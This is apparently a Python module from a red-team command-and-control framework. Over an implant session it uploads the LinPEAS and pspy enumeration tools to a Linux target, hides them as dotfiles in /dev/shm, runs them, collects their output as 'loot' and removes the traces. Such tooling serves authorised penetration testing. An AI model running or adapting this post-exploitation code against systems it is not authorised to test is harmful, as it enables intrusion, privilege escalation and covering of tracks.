"""
Linux privilege escalation operations: LinPEAS and pspy.

Each public function is a standalone entry point callable from action_runner
via python_module command type.
"""

import asyncio
from pathlib import Path

from .base import BaseOperation, save_loot_file, upload_overwrite, execute_long, extract_download_data, generate_peas_report
from .armory import get_script_path
from ..core.database import get_db, execute_write


def _is_checked(val) -> bool:
    """Check if a checkbox form value is truthy."""
    if isinstance(val, str):
        return val.lower() not in ("false", "0", "off", "")
    return bool(val)


async def run_linpeas(op_id: str, session_id: str, params: dict):
    """Upload and execute LinPEAS on the target, capture output, then remove.

    Runs LinPEAS in the background with output redirected to a file, polls
    for completion via a sentinel file, then downloads the output.  This
    avoids the gRPC DEADLINE_EXCEEDED that occurs when LinPEAS runs longer
    than the Sliver execute timeout.

    Parameters:
        filepath: Path to linpeas.sh on the operator machine
        all_checks: If checked, adds -a (thorough) flag
        password: If set (and all_checks is on), adds -P <password>
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    all_checks = _is_checked(params.get("all_checks", True))
    password = params.get("password", "").strip()

    if filepath:
        local_path = Path(filepath)
    else:
        local_path = get_script_path("linpeas")

    if not local_path.exists():
        op.log(f"LinPEAS not found at {local_path}", level="error")
        return

    script_data = local_path.read_bytes()
    op.log(f"Loaded LinPEAS ({len(script_data)} bytes) from {local_path.name}")

    # Upload to a temp location
    remote_path = "/dev/shm/.linpeas.sh"
    output_path = "/dev/shm/.linpeas.out"
    done_path = "/dev/shm/.linpeas.done"

    op.log_cmd("upload", local_path.name, dest=remote_path)
    try:
        await upload_overwrite(session, remote_path, script_data)
    except Exception as e:
        op.log(f"Upload failed: {e}", level="error")
        return

    # Build arguments: always -q, optionally -a and -P <password>
    args = ["-q"]
    if all_checks:
        args.append("-a")
        if password:
            args.extend(["-P", password])

    args_str = " ".join(args)

    # Launch LinPEAS in the background: redirect stdout/stderr to a file,
    # then touch a sentinel when done.  The execute RPC returns immediately
    # because the shell backgrounds the process.
    max_duration = 1800  # 30 min hard limit
    cmd = (
        f'chmod +x {remote_path} && '
        f'(timeout -k 10 {max_duration} {remote_path} {args_str} '
        f'> {output_path} 2>&1; touch {done_path}) &'
    )
    op.log(f"[*] execute -- /bin/sh -c {remote_path} {args_str} (background, max {max_duration}s)")
    try:
        await execute_long(session, "/bin/sh", ["-c", cmd], output=False, timeout=30)
    except Exception as e:
        op.log(f"Failed to launch LinPEAS: {e}", level="error")
        return

    # Poll for the sentinel file that signals completion
    poll_interval = 15
    max_wait = max_duration + 60
    elapsed = 0
    op.log("Waiting for LinPEAS to finish...")

    while elapsed < max_wait:
        await asyncio.sleep(poll_interval)
        elapsed += poll_interval

        try:
            result = await execute_long(
                session, "/bin/sh",
                ["-c", f'test -f {done_path} && echo DONE || echo RUNNING'],
                output=True, timeout=15,
            )
            status = (result.Stdout or b"").decode().strip()
            if status == "DONE":
                break
        except Exception:
            # Session hiccup — keep trying
            pass
    else:
        op.log(f"LinPEAS did not finish within {max_wait}s", level="warn")

    # Download the output file
    try:
        op.log(f"[*] download -- {output_path}")
        dl = await session.download(output_path)
        raw = extract_download_data(dl)
        stdout = raw.decode("utf-8", errors="replace") if raw else ""
    except Exception as e:
        op.log(f"Failed to download LinPEAS output: {e}", level="error")
        stdout = ""

    if stdout.strip():
        local_file = save_loot_file(op.op_id, op.session_id, "linpeas_output.txt", stdout.encode())
        op.store_loot(
            "enumeration",
            "LinPEAS Results",
            file_path=local_file,
            description=f"LinPEAS enumeration output ({args_str})",
            size_bytes=len(stdout),
        )
        op.log(f"LinPEAS output collected ({len(stdout)} bytes)")
        display = stdout[:102400]
        if len(stdout) > 102400:
            display += f"\n\n[... truncated, {len(stdout):,} bytes total — see Results for full output]"
        op.log(display, level="output")

        # Generate HTML report via ParsingPeas
        db = get_db()
        row = db.execute(
            "SELECT id FROM loot WHERE operation_id=? AND name='LinPEAS Results' ORDER BY id DESC LIMIT 1",
            (op.op_id,),
        ).fetchone()
        if row:
            loot_id = row["id"]
            output_dir = str(Path(local_file).parent)
            report_path = generate_peas_report(stdout, output_dir, loot_id)
            if report_path:
                execute_write("UPDATE loot SET report_path=? WHERE id=?", (report_path, loot_id))
                op.log("ParsingPeas HTML report generated")
    else:
        op.log("LinPEAS produced no output", level="warn")

    # Clean up all temp files
    for path in (remote_path, output_path, done_path):
        try:
            await session.rm(path)
        except Exception:
            pass
    op.log(f"[*] rm -- {remote_path} {output_path} {done_path}")


async def run_pspy(op_id: str, session_id: str, params: dict):
    """Upload and execute pspy for process monitoring on the target.

    Runs pspy in two modes (with and without filesystem events) for a
    configurable duration, then uploads the output.

    Parameters:
        filepath: Path to pspy binary on the operator machine
        duration: How long to run each mode in seconds (default: 30)
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    duration = int(params.get("duration", 30))

    if filepath:
        local_path = Path(filepath)
    else:
        local_path = get_script_path("pspy")

    if not local_path.exists():
        op.log(f"pspy not found at {local_path}", level="error")
        return

    binary_data = local_path.read_bytes()
    op.log(f"Loaded pspy ({len(binary_data)} bytes) from {local_path.name}")

    # Upload to /dev/shm
    remote_path = "/dev/shm/.pspy"

    op.log_cmd("upload", local_path.name, dest=remote_path)
    try:
        await upload_overwrite(session, remote_path, binary_data)
    except Exception as e:
        op.log(f"Upload failed: {e}", level="error")
        return

    # Make executable
    await session.execute("/bin/chmod", ["+x", remote_path], output=True)

    output_parts = []

    # Run pspy -i 1000 for duration seconds (process events only)
    timeout = duration + 10
    cmd1 = f'timeout {duration} {remote_path} -i 1000 2>&1 || true'
    op.log(f"[*] execute -- pspy -i 1000 ({duration}s)")
    try:
        result = await execute_long(session, "/bin/sh", ["-c", cmd1], output=True, timeout=timeout)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if stdout.strip():
            output_parts.append("=== pspy -i 1000 (process events) ===\n")
            output_parts.append(stdout)
            op.log(f"pspy process events collected ({len(stdout)} bytes)")
    except Exception as e:
        op.log(f"pspy -i 1000 failed: {e}", level="warn")

    # Run pspy -f -i 1000 for duration seconds (process + filesystem events)
    cmd2 = f'timeout {duration} {remote_path} -f -i 1000 2>&1 || true'
    op.log(f"[*] execute -- pspy -f -i 1000 ({duration}s)")
    try:
        result = await execute_long(session, "/bin/sh", ["-c", cmd2], output=True, timeout=timeout)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if stdout.strip():
            output_parts.append("\n=== pspy -f -i 1000 (process + filesystem events) ===\n")
            output_parts.append(stdout)
            op.log(f"pspy filesystem events collected ({len(stdout)} bytes)")
    except Exception as e:
        op.log(f"pspy -f -i 1000 failed: {e}", level="warn")

    # Save combined output
    if output_parts:
        combined = "".join(output_parts)
        local_file = save_loot_file(op.op_id, op.session_id, "pspy_output.txt", combined.encode())
        op.store_loot(
            "enumeration",
            "pspy Process Monitor",
            file_path=local_file,
            description=f"pspy process monitoring ({duration}s per mode)",
            size_bytes=len(combined),
        )
        op.log(f"pspy output collected ({len(combined)} bytes total)")
        display = combined[:102400]
        if len(combined) > 102400:
            display += f"\n\n[... truncated, {len(combined):,} bytes total — see Results for full output]"
        op.log(display, level="output")
    else:
        op.log("pspy produced no output", level="warn")

    # Clean up
    try:
        op.log(f"[*] rm -- {remote_path}")
        await session.rm(remote_path)
    except Exception:
        op.log(f"Could not clean up {remote_path}", level="debug")
